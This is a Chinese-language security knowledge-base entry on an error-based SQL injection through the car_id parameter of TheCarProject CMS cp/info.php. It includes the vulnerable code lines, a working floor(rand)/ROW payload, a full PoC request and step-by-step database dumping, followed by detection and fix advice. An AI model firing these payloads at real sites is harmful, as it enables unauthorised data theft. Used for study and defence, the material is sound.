---
id: web-generic-sqli-thecarproject-cp-info-carid-numeric-error-based
title: TheCarProject CMS cp/info.php 的 car_id 未加引号直拼数值型 SQL 注入：ROW(1,1)+floor(rand) 报错回显藏在 hidden 表单
type: scenario
domain: web
path: web/generic/sqli
technique: thecarproject-cp-info-carid-numeric-error-based-sqli
tags:
- sqli
- php
- mysql
- error-based
- floor-rand
- row-constructor
- cms
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1343
  verified_at: '2026-12-17T02:56:42+08:00'
  notes: 已对照原文全文及图 04-12 核对：cp/info.php 第9-10行 car_id 直赋 motor_id、第188/285/342行 STOCK_ID = $motor_id 无引号拼接、第343-344行 mysqli_fetch_array 取 FILE_NAME、第347/350行 hidden input image 提交 smtp_info.php，均与源码截图一致；MySQL CLI 复现（version()/database() 报错与 Duplicate entry 文本）与图05/06 一致；ROW(1,1) 行构造器与 floor(rand) 机理说明正确；原文未标注受影响版本（10.3.12-MariaDB-2 仅为测试环境）；无来源字段与赛事名。
url: /docs/web/generic/sqli/web-generic-sqli-thecarproject-cp-info-carid-numeric-error-based/
draft: false
kb_aliases:
- TheCarProject SQL注入
- cp/info.php car_id 注入
- STOCK_ID motor_id 注入
- motor_images 注入
- car_id 数字型注入
---

## 一句话结论

TheCarProject CMS 的 `cp/info.php` 把 GET 参数 `car_id` 不做任何过滤直接赋给 `$motor_id`，再原样拼进多处 `... where STOCK_ID = " . $motor_id` 的 SQL 字符串（数值上下文，无需引号闭合）；用 `-1 or 1=1 and (SELECT 1 and ROW(1,1)>(SELECT COUNT(*),CONCAT(...,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.COLLATIONS GROUP BY x)a)` 做报错注入，错误信息（拼接 版本/库名 等）经 `FILE_NAME` 字段回显到页面 hidden input `image` 的 value 中。

## 原理

- **入口与 sink**：`cp/info.php` 第 9-10 行 `if(isset($_GET['car_id'])){ $motor_id = $_GET['car_id']; ...` 不做 `intval`/转义/参数化。`$motor_id` 随后在文件多处被直接拼接进 SQL：
  - 第 188 行：`$cpr_image = mysqli_query($link,"SELECT STOCK_ID, FILE_NAME FROM motor_images where STOCK_ID = " . $motor_id);`
  - 第 285 行：`$cpr_image_sql = "SELECT STOCK_ID, FILE_NAME FROM motor_images where STOCK_ID = " . $motor_id;`
  - 第 342 行：`$cpr_images = mysqli_query($link,"SELECT STOCK_ID, FILE_NAME FROM motor_images where STOCK_ID = " . $motor_id . " LIMIT 1");`
  
  参数落在等号后且 SQL 里没有引号包围 → 数字型注入，无需 `'`/`"` 闭合，`?man_id=3&car_id=-1 or ...` 即可生效（`man_id` 是另一个未过滤的 GET 参数，本文未展开）。
- **回显点不在正文而在 hidden 表单**：第 343-344 行 `$cpr_image_mail = mysqli_fetch_array($cpr_images); $cpr_image_single = $cpr_image_mail['FILE_NAME'];`，随后第 350 行 `<input type="hidden" name="image" value="<?php echo $company_url . $cpr_image_single;?>">` 把该值放进 POST 到 `smtp_info.php` 的表单。mysqli 查询失败时错误文本被取到 `FILE_NAME`，抓包或在响应 HTML 中查 `name="image"` 的 value 即可读到数据库错误信息。
- **`ROW(1,1) > (SELECT ...)` 的作用**：`COUNT(*), CONCAT(...)` 返回两列，不能直接和标量比较；行构造器 `ROW(1,1)` 与行子查询 (count, 拼接串) 比较（先按第一列 1 > count 定真假），既满足多列子查询的语法要求，又强制子查询被求值，因此 `1 and ROW(1,1) > (...)` 能把双列 floor-rand 子查询塞进条件里。
- **`FLOOR(RAND(0)*2)` + `GROUP BY x` 为何报错**：`floor(rand(0)*2)` 产生确定序列 0,1,1,0,1…；`GROUP BY` 建唯一键临时表时同一行的键可能先检查、插入时重新求值，第 3 行插入键 1 时撞上已有键，抛 `Duplicate entry '...' for key 'group_key'`，错误文本带上 `CONCAT` 拼接内容（PoC 用 `CHAR(95),CHAR(33),CHAR(64),CHAR(52),...` 与 `0x3a` 拼出 `_!@4dilemma:` 作可辨识前缀）。
- **外带数据**：把 `CONCAT` 的一部分换成 `version()` / `database()` / 子查询（配合 `0x26` 或 `0x3a` 分隔符），重复键错误就变成可读的数据回显；长数据用 `SUBSTR` 分片。

## 触发条件

- 目标为存在 `cp/info.php` 的 TheCarProject CMS，`car_id` 参数可从外网访问且未加过滤；
- MySQL/MariaDB，数据库错误信息通过 `mysqli_fetch_array` 取 `FILE_NAME` 后写入页面 hidden input，可被响应读到；
- `information_schema.COLLATIONS` 行数 ≥3，满足 `floor(rand(0))` 重复键触发条件；
- 注入点在数字上下文，无需闭合引号（`car_id=-1 or ...`）。

## 利用步骤

1. 确认入口：请求 `cp/info.php?man_id=3&car_id=3`，看响应 hidden `image` 字段；把 `car_id` 改为 `3 and 1=2` 或触发语法错误，确认报错回显路径。
2. 发送报错 PoC：
   `cp/info.php?man_id=3&car_id=-1 or 1=1 and (SELECT 1 and ROW(1,1)>(SELECT COUNT(*),CONCAT(CHAR(95),CHAR(33),CHAR(64),CHAR(52),CHAR(100),CHAR(105),CHAR(108),CHAR(101),CHAR(109),CHAR(109),CHAR(97),0x3a,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.COLLATIONS GROUP BY x)a)`
3. 在响应 HTML 的 `<input type="hidden" name="image" value="...">` 里读错误，形如 `Duplicate entry '...' for key 'group_key'`；把 `CONCAT` 数据源换成 `CONCAT(version(),0x26,FLOOR(RAND(0)*2))` 爆版本、换 `database()` 爆库名、换 `(select table_name from information_schema.tables ... limit 0,1)` 爆表名，逐步拖库。
4. 长字段用 `SUBSTR(...,1,n)` / `LIMIT` 分片取；`man_id` 等相邻参数同样检查是否过滤。
5. 修复验证：`car_id` 用 `intval()`/绑定参数，或在 SQL 内加引号并 `mysqli_real_escape_string`；连接字符集用 utf8mb4 防宽字节；写库数据取出再拼接时同样转义防二次注入。

## PoC

```text
GET /TheCarProject/cp/info.php?man_id=3&car_id=-1 or 1=1 and (SELECT 1 and ROW(1,1)>(SELECT COUNT(*),CONCAT(version(),0x26,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.COLLATIONS GROUP BY x)a) HTTP/1.1

# 响应 HTML 片段（hidden 表单回显）:
<input type="hidden" name="image" value="...Duplicate entry '10.3.12-MariaDB-2&1' for key 'group_key'...">
```

```sql
-- 等价 CLI 复现（原文测试）:
select count(*),concat(version(),0x26,floor(rand(0)*2))x from test.ama group by x;
-- ERROR 1062 (23000): Duplicate entry '10.3.12-MariaDB-2&1' for key 'group_key'
select 1,count(*),concat(database(),0x26,floor(rand(0)*2))x from information_schema.columns group by x;
-- ERROR 1062 (23000): Duplicate entry 'mysql&1' for key 'group_key'
```

## 变体与关联

- 变体：`ROW(1,1) > (SELECT ...)` 只是让双列子查询合法的写法；也可用 `(SELECT 1 FROM (SELECT COUNT(*),CONCAT(...)x FROM ... GROUP BY x)a)` 的标准 floor 报错形式，或改 `updatexml`/`extractvalue`。
- 回显点变体：SQL 结果被取成 `FILE_NAME` 后写进 `<input type=hidden name="image">` 并随表单 POST 到 `smtp_info.php`，要在响应 HTML / 抓包里找 hidden `image` 值，而不是页面正文。
- 关联：[[web-generic-sqli-error-based-extraction]]、[[web-generic-sqli-mysql-floor-rand-groupby-trigger-mechanics]]、[[web-generic-sqli-mysql-error-payload-syntax-mutation]]、[[web-generic-sqli-beescms-admin-multi-point-numeric-delete-parent-injection]]。
- 边界：文章只给了公开 PoC 与 SQL CLI 复现截图，未展示完整 HTTP 响应包；实际回显受 PHP 错误显示设置影响，需按目标验证。

## 检测与防御

- 检测：对 `cp/info.php` 的 `car_id` 做数值校验（非纯数字拒绝）或 WAF 拦截 `ROW(`、`FLOOR(RAND`、`INFORMATION_SCHEMA` 等关键词；日志中 `Duplicate entry` 错误刷屏提示报错注入。
- 修复：`car_id` 用 `intval()`/`(int)` 强转或预处理绑定；SQL 变量加引号并 `mysqli_real_escape_string`；连接字符集统一 utf8mb4 避免宽字节；写库数据取出再拼接时同样转义防二次注入；关闭 display_errors，避免数据库错误写入响应。
